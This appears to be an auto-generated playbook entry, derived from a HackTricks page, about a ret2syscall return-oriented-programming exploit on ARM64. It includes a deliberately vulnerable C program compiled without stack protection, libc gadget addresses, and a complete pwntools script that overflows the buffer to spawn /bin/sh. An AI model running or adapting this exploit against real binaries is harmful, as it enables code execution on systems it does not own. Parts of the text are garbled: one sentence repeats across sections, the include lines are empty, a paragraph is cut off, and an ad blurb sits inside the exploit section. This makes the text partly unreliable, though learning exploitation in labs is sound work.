# Ret2syscall - ARM64

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-13BEDE669CAB7129`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/rop-return-oriented-programing/rop-syscall-execv/ret2syscall-arm64.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/rop-syscall-execv/ret2syscall-arm64.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `ret2libc`
**Platform:** Unknown
**Difficulty:** 

## Description

We are going to use the example from the page: {% content-ref url="../../stack-overflow/ret2win/ret2win-arm64.md" %} ret2win-arm64.md {% endcontent-ref %} Compile without pie and canary:

## Concept

We are going to use the example from the page: {% content-ref url="../../stack-overflow/ret2win/ret2win-arm64.md" %} ret2win-arm64.md {% endcontent-ref %} Compile without pie and canary:

## Objective

Reproduce the documented solution for Ret2syscall - ARM64 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Code
- Code (command 2)
- Gadgets
- Exploit

## Tools

python, pwntools, file

## Phases

### analysis: Code

We are going to use the example from the page: {% content-ref url="../../stack-overflow/ret2win/ret2win-arm64.md" %} ret2win-arm64.md {% endcontent-ref %} Compile without pie and canary:

```c
#include 
#include 

void win() {
    printf("Congratulations!\n");
}

void vulnerable_function() {
    char buffer[64];
    read(STDIN_FILENO, buffer, 256); // <-- bof vulnerability
}

int main() {
    vulnerable_function();
    return 0;
}
```

### analysis: Code (command 2)

We are going to use the example from the page: {% content-ref url="../../stack-overflow/ret2win/ret2win-arm64.md" %} ret2win-arm64.md {% endcontent-ref %} Compile without pie and canary:

```bash
clang -o ret2win ret2win.c -fno-stack-protector
```

### analysis: Gadgets

In order to prepare the call for the syscall it's needed the following configuration: x8: 221 Specify sys_execve x0: ptr to "/bin/sh" specify file to execute x1: 0 specify no arguments passed x2: 0 specify no environment variables passed Using ROPgadget.py I was able to locate the following gadgets in the libc library of the machine: {% code overflow="wrap" %} With the previous gadgets we can control all the needed registers from the stack and use x5 to jump to the second gadget to call the sysc

Documented artifact:
;Load x0, x1 and x3 from stack and x5 and call x5
0x0000000000114c30: 
    ldp x3, x0, [sp, #8] ; 
    ldp x1, x4, [sp, #0x18] ; 
    ldr x5, [sp, #0x58] ; 
    ldr x2, [sp, #0xe0] ; 
    blr x5

;Move execve syscall (0xdd) to x8 and call it
0x00000000000bb97c : 
    nop ; 
    nop ; 
    mov x8, #0xdd ; 
    svc #0

### exploitation: Exploit

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @hacktricks\_live. Share your hacking tricks by submitting PRs to the HackTricks and HackTric

```python
from pwn import *

p = process('./ret2syscall')
elf = context.binary = ELF('./ret2syscall')
libc = ELF("/usr/lib/aarch64-linux-gnu/libc.so.6")
libc.address = 0x0000fffff7df0000 # ASLR disabled
binsh = next(libc.search(b"/bin/sh")) 

stack_offset = 72

#0x0000000000114c2c : bl #0x133070 ; ldp x3, x0, [sp, #8] ; ldp x1, x4, [sp, #0x18] ; ldr x5, [sp, #0x58] ; ldr x2, [sp, #0xe0] ; blr x5
load_x0_x1_x2 = libc.address + 0x114c30 # ldp x3, x0, [sp, #8] ; ldp x1, x4, [sp, #0x18] ; ldr x5, [sp, #0x58] ; ldr x2, [sp, #0xe0] ; blr x5

# 0x00000000000bb97c : nop ; nop ; mov x8, #0xdd ; svc #0
call_execve = libc.address + 0xbb97c

print("/bin/sh in: " + hex(binsh))
print("load_x0_x1_x2 in: " + hex(load_x0_x1_x2))
print("call_execve in: " + hex(call_execve))

# stack offset
bof = b"A" * (stack_offset)
bof += p64(load_x0_x1_x2)

# ldp x3, x0, [sp, #8]
rop = b"BBBBBBBBBBBBBBBB" #x3
rop += p64(binsh) #x0

# ldp x1, x4, [sp, #0x18]
rop += b"C"*(0x18 - len(rop))
rop += p64(0x00) # x1
rop += b"CCCCCCCC" #x4

# ldr x5, [sp, #0x58]
rop += b"D"*(0x58 - len(rop))
rop += p64(call_execve) # x5

# ldr x2, [sp, #0xe0]
rop += b"E" * (0xe0 - len(rop))
rop += p64(0x00) # x2

payload = bof + rop

p.sendline(payload)

p.interactive()
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/rop-return-oriented-programing/rop-syscall-execv/ret2syscall-arm64.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/rop-syscall-execv/ret2syscall-arm64.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
